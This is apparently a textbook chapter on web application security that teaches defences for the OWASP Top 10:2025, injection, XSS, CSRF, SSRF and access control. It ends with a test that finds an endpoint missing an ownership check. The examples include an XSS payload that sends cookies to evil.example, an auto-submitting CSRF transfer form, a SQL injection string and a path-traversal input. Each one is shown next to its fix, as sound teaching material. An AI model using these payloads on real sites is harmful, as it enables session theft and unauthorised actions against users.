---
description: The OWASP Top 10:2025, injection, XSS, CSRF, SSRF and access control, with a test that finds the endpoint you forgot.
---

# 36. Web Application Security

Most web vulnerabilities come from two mistakes: trusting input, and forgetting to check authorisation. Each has a standard, well-tested defence that you should apply by default.
{ .lead }

Core for **backend** and **full-stack** engineers
{ .meta }

## 36.1 OWASP Top 10:2025

The [current edition](https://owasp.org/Top10/2025/0x00_2025-Introduction/) replaces the list of 2021.

| Rank | Category | Example | Main defence |
|---|---|---|---|
| A01 | **Broken Access Control** (now includes SSRF) | Change `/invoices/1001` to `1002` and read it | Check the object's owner on every request |
| A02 | **Security Misconfiguration** | Debug mode in production, default passwords, public buckets | Automated, reviewed configuration |
| A03 | **Software Supply Chain Failures** | A malicious dependency or build step | Lockfiles, scanning, signed artifacts |
| A04 | Cryptographic Failures | Passwords hashed with MD5 | [Chapter 34](34-cryptography.md) |
| A05 | Injection | SQL, shell commands, XSS | Parameters, output encoding |
| A06 | Insecure Design | Unlimited password-reset attempts | Threat modelling, abuse tests |
| A07 | Authentication Failures | Credential stuffing, weak sessions | MFA, rate limits ([Chapter 38](38-iam.md)) |
| A08 | Software or Data Integrity Failures | Unsafe deserialisation, unsigned updates | Signatures, no `pickle` on outside data |
| A09 | Security Logging and Alerting Failures | A breach unnoticed for months | Log security events, alert on them |
| A10 | **Mishandling of Exceptional Conditions** (new) | An error that lets the request through | Fail closed, test the error paths |

## 36.2 SQL injection

```python
import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (name TEXT, is_admin INT)")
db.execute("INSERT INTO users VALUES ('alice', 0), ('admin', 1)")
name = "nobody' OR '1'='1"                       # typed by an attacker

# VULNERABLE: the input becomes part of the program
print(db.execute(f"SELECT name FROM users WHERE name = '{name}'").fetchall())

# SAFE: the input is always data
print(db.execute("SELECT name FROM users WHERE name = ?", (name,)).fetchall())
```

```text title="Output"
[('alice',), ('admin',)]
[]
```

In the first query, the quote in the input ends the text, and the rest is read as SQL:

$$
\underbrace{\text{name} = \text{'nobody'}}_{\text{false}} \;\text{OR}\; \underbrace{\text{'1'} = \text{'1'}}_{\text{true}} \;=\; \text{true for every row}
$$

With a parameter, the database receives the query's structure first and the value separately. The value can no longer change the structure.

**The rule:** never build a query by joining strings. Table and column names cannot be parameters, so choose them from a fixed list. Give the application's database user few rights, so a mistake stays small.

The same idea covers shell commands. Use `subprocess.run(["convert", path, out])` with a list, never `shell=True` with user input. A path that begins with `-` can still be read as an option, so generate file names yourself.

## 36.3 Cross-site scripting (XSS)

If user input is shown as active HTML, the attacker's script runs in another user's browser **with that user's rights**.

| Type | How it arrives |
|---|---|
| Stored | Saved, for example in a comment, and shown to every visitor |
| Reflected | Taken from the request, such as a search term in the URL |
| DOM-based | The page's own JavaScript writes unsafe data into the page |

```python
from html import escape

comment = '<img src=x onerror="fetch(`https://evil.example/?c=`+document.cookie)">'
print(escape(comment))                           # shown as text, not executed
```

```text title="Output"
&lt;img src=x onerror=&quot;fetch(`https://evil.example/?c=`+document.cookie)&quot;&gt;
```

The defences, in order: templates that escape automatically (Jinja2, React), no `innerHTML` or `|safe` with user data, a cleaning library with an allowlist for rich text (DOMPurify, nh3), a **Content Security Policy** that blocks inline scripts, and `HttpOnly` cookies that scripts cannot read.

Escaping depends on the *place*. Text that is safe between tags may be dangerous inside a script, a URL or a style.

## 36.4 Cross-site request forgery (CSRF)

The browser attaches your cookies to requests automatically, even when *another* site triggers them:

```html
<!-- on evil.example: sends a transfer with the visitor's logged-in session -->
<form action="https://bank.example/transfer" method="POST">
  <input name="to" value="attacker"><input name="amount" value="50000">
</form>
<script>document.forms[0].submit()</script>
```

Defences: set `SameSite=Lax` or `Strict` on session cookies *explicitly* (not every browser assumes it), use the framework's anti-CSRF token, check the `Origin` header, never change data on a GET, and ask for the password again before critical actions. An API that expects an `Authorization` header is not exposed, because browsers do not add that header by themselves.

| | XSS | CSRF |
|---|---|---|
| Attacker's code runs | In *your* site | In *their* site |
| Attacker can | Read and do everything the user can | Send requests, but not read the answers |
| Main defence | Escaping, CSP | SameSite, tokens |

XSS defeats CSRF protection, because the script can read the token.

## 36.5 Server-side request forgery (SSRF)

Some features fetch a URL given by the user: "import image from link", webhooks, PDF generation. An attacker supplies an *internal* address, such as `http://169.254.169.254/`, where cloud machines receive their credentials.

```python
import ipaddress, socket
from urllib.parse import urlparse

def is_safe_url(url: str) -> bool:
    p = urlparse(url)
    if p.scheme != "https" or not p.hostname:
        return False
    for *_, address in socket.getaddrinfo(p.hostname, p.port or 443):
        ip = ipaddress.ip_address(address[0])
        ip = getattr(ip, "ipv4_mapped", None) or ip          # ::ffff:10.0.0.1
        if not ip.is_global or ip.is_multicast:              # only public addresses
            return False
    return True

for url in ("http://8.8.8.8/", "https://169.254.169.254/latest/", "https://10.0.0.5/",
            "https://[::ffff:127.0.0.1]/", "https://100.64.0.1/", "https://8.8.8.8/"):
    print(f"{url:34s} {is_safe_url(url)}")
```

```text title="Output"
http://8.8.8.8/                    False
https://169.254.169.254/latest/    False
https://10.0.0.5/                  False
https://[::ffff:127.0.0.1]/        False
https://100.64.0.1/                False
https://8.8.8.8/                   True
```

Asking "is it public?" is safer than listing private ranges, because a list always misses one.

!!! warning "The check alone is not enough"

    An attacker's DNS server can return a public address for the check and an internal one for the request a moment later (**DNS rebinding**). Connect to the address you checked, re-check every redirect, and send such traffic through an outgoing proxy. If you know which sites are needed, allow only those. On AWS, require IMDSv2.

## 36.6 Broken access control

This is number one for good reason. Authentication says *who* you are. Authorisation decides *what you may do*, and must be checked on the server, for each object, on each request:

```py
@app.get("/v1/invoices/{invoice_id}")
def get_invoice(invoice_id: int, user: User = Depends(current_user)):
    invoice = repo.get_invoice(invoice_id)
    if invoice is None or invoice.owner_id != user.id:
        raise HTTPException(404)        # 404 does not confirm that the invoice exists
    return invoice
```

Better still, make the mistake hard to write: let the repository *require* the owner, as in `repo.get_invoice(invoice_id, owner=user.id)`.

Hiding a button is not access control. Neither are random IDs. A UUID is hard to guess, but it appears in links, logs and screenshots. Use both random IDs and checks.

## 36.7 Other classics

| Vulnerability | Mistake | Defence |
|---|---|---|
| Insecure deserialisation | `pickle.loads(user_data)` | JSON with a schema, `yaml.safe_load` |
| Path traversal | `open("/uploads/" + name)` with `../` | Resolve the path, check it stays inside |
| Unrestricted upload | Accepting `.html`, serving it from your domain | Check content, limit size, random names, separate domain |
| Open redirect | `?next=https://evil.example` | Allow only known targets |
| Mass assignment | Writing the request's JSON straight to the database | A schema with only the allowed fields |
| Verbose errors | Stack traces shown to users | A general message, details in the log |
| Missing rate limits | Unlimited login attempts | Limits per account *and* per address |

```python
from pathlib import Path

BASE = Path("/srv/uploads")

def safe_path(name: str) -> Path:
    path = (BASE / name).resolve()
    if not path.is_relative_to(BASE):
        raise ValueError("outside the upload folder")
    return path

for name in ("photo.jpg", "../../etc/passwd", "/etc/passwd"):
    try: print(safe_path(name))
    except ValueError as e: print(f"{name}: {e}")
```

```text title="Output"
/srv/uploads/photo.jpg
../../etc/passwd: outside the upload folder
/etc/passwd: outside the upload folder
```

The third case surprises many people. Joining with an *absolute* path discards the base completely.

## 36.8 Security headers

```http
Strict-Transport-Security: max-age=63072000; includeSubDomains
Content-Security-Policy: default-src 'self'; object-src 'none'; frame-ancestors 'none'
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Set-Cookie: __Host-session=...; Secure; HttpOnly; SameSite=Lax; Path=/
```

Introduce HSTS with a short `max-age` and raise it when everything works. Browsers remember it, so a mistake cannot be withdrawn quickly. Test a new CSP with `Content-Security-Policy-Report-Only` first.

## 36.9 The supply chain

Your application is mostly code by other people. Pin versions *and hashes* in a lockfile, scan in CI, generate an SBOM, look at new dependencies before adding them (is the name spelled correctly? who maintains it?), pin CI actions to a commit, and sign what you build. [Chapter 24](../part-4/24-cicd-iac.md) describes a real attack of this kind.

## 36.10 Real problem: the endpoint everybody forgot

**Situation.** A customer reports that changing the number in an invoice link shows another company's invoice. The fix takes five minutes. Then the manager asks the real question: "Are there more of these?" The API has 60 endpoints and new ones every week.

**Model.** First, how serious is it? Invoice numbers are consecutive. With 50,000 invoices and a script making 10 requests per second:

$$
\frac{50{,}000}{10} = 5{,}000 \text{ s} \approx 83 \text{ minutes for everything}
$$

Each request looks normal and returns status 200, so no error alert appears.

Now consider how the bug was born. Each endpoint needs the check, and each is written by hand. If a developer forgets with probability 2%, then across 60 endpoints

$$
P(\text{at least one hole}) = 1 - 0.98^{60} \approx 70\%
$$

Careful review lowers the 2%, but new endpoints keep coming. The missing check must be found **by a machine, by default**.

**Analysis.** The framework knows all its routes. So a test can visit *every* endpoint, including those written next year, and try it as nobody, as a stranger and as the owner:

```python
from fastapi import Depends, FastAPI, Header, HTTPException
from fastapi.testclient import TestClient

app = FastAPI()
INVOICES = {1: {"owner": "alice", "total": 4300}}

def current_user(authorization: str = Header(None)) -> str:
    if not authorization: raise HTTPException(401)
    return authorization.removeprefix("Bearer ")            # simplified for this example

def owned(invoice_id: int, user: str = Depends(current_user)):
    invoice = INVOICES.get(invoice_id)
    if invoice is None or invoice["owner"] != user: raise HTTPException(404)
    return invoice

@app.get("/invoices/{invoice_id}")
def read(invoice=Depends(owned)): return invoice

@app.get("/invoices/{invoice_id}/items")
def items(invoice=Depends(owned)): return []

@app.get("/invoices/{invoice_id}/pdf")                      # added in a hurry
def pdf(invoice_id: int, user: str = Depends(current_user)): return INVOICES[invoice_id]

@app.get("/health")
def health(): return "ok"

PUBLIC = {"/health"}                                        # exceptions are explicit
client = TestClient(app)
status = lambda url, who: client.get(url, headers=who and {"Authorization": f"Bearer {who}"}
                                     or {}).status_code
print(f"{'endpoint':32s}nobody  stranger  owner")
for path in sorted(app.openapi()["paths"]):
    url = path.replace("{invoice_id}", "1")
    got = [status(url, who) for who in (None, "mallory", "alice")]
    ok = path in PUBLIC or (got[0] == 401 and got[1] in (403, 404) and got[2] == 200)
    print(f"{path:32s}{got[0]:4d}{got[1]:9d}{got[2]:9d}   {'ok' if ok else 'HOLE'}")
```

```text title="Output"
endpoint                        nobody  stranger  owner
/health                          200      200      200   ok
/invoices/{invoice_id}           401      404      200   ok
/invoices/{invoice_id}/items     401      404      200   ok
/invoices/{invoice_id}/pdf       401      200      200   HOLE
```

The PDF route checks *that* you are logged in and not *who* you are. It is the most common form of this bug.

**Decision.**

1. Move the check into **one shared dependency** (`owned`). Secure code becomes shorter than insecure code.
2. Run this test in CI. A new endpoint fails until it is safe or is listed in `PUBLIC`, where a reviewer sees it.
3. Repeat the test for PUT and DELETE, and for each role.
4. **Alert** when one user requests many different IDs that do not exist or are not theirs.
5. Find out whether anyone used the hole. [Chapter 39](39-threat-modelling.md) continues this story.

**Where the model breaks.** The test finds holes in objects identified by the URL. It does not see an ID inside a JSON body, extra fields in a response, or rules about state ("only unpaid invoices may be changed"). Those need specific tests. Also, the 2% is a guess, though the conclusion holds for any figure that is not close to zero.

## Pitfalls

- **Validation only in the browser.** The attacker does not use your page.
- **Blocklists of "bad" characters.** Use parameters and allowlists.
- **Catching an exception and carrying on** in code that decides about access.
- **Returning whole database rows.** Someday a row will contain a password hash.

## Interview questions

??? question "Explain SQL injection and how parameterised queries prevent it."

    Input joined into the query text can change its meaning. With parameters, the structure is fixed first and the value is only ever data.

??? question "What is the difference between XSS and CSRF?"

    XSS runs the attacker's script inside your site. CSRF makes the victim's browser send unwanted requests to your site from elsewhere.

??? question "What is SSRF and why is it dangerous in the cloud?"

    The server fetches an address the attacker chose. It can reach internal services and the metadata endpoint that hands out credentials.

??? question "How do you prevent IDOR?"

    Check ownership on the server for each object and request, ideally in shared code, and test with a second user's account.

??? question "What does a Content Security Policy do?"

    It tells the browser which sources of scripts and other content are allowed, so an injected script is often blocked.

??? question "Name the top three categories of the OWASP Top 10:2025."

    Broken access control, security misconfiguration, software supply chain failures.

??? question "How would you check that no endpoint is missing an authorisation check?"

    List all routes automatically and call each one without login, as another user and as the owner. Fail the build for any unexpected result.

!!! abstract "On the job"

    General backend interviews now include secure coding. Application-security roles expect you to find these bugs in a code review and explain the fix precisely.
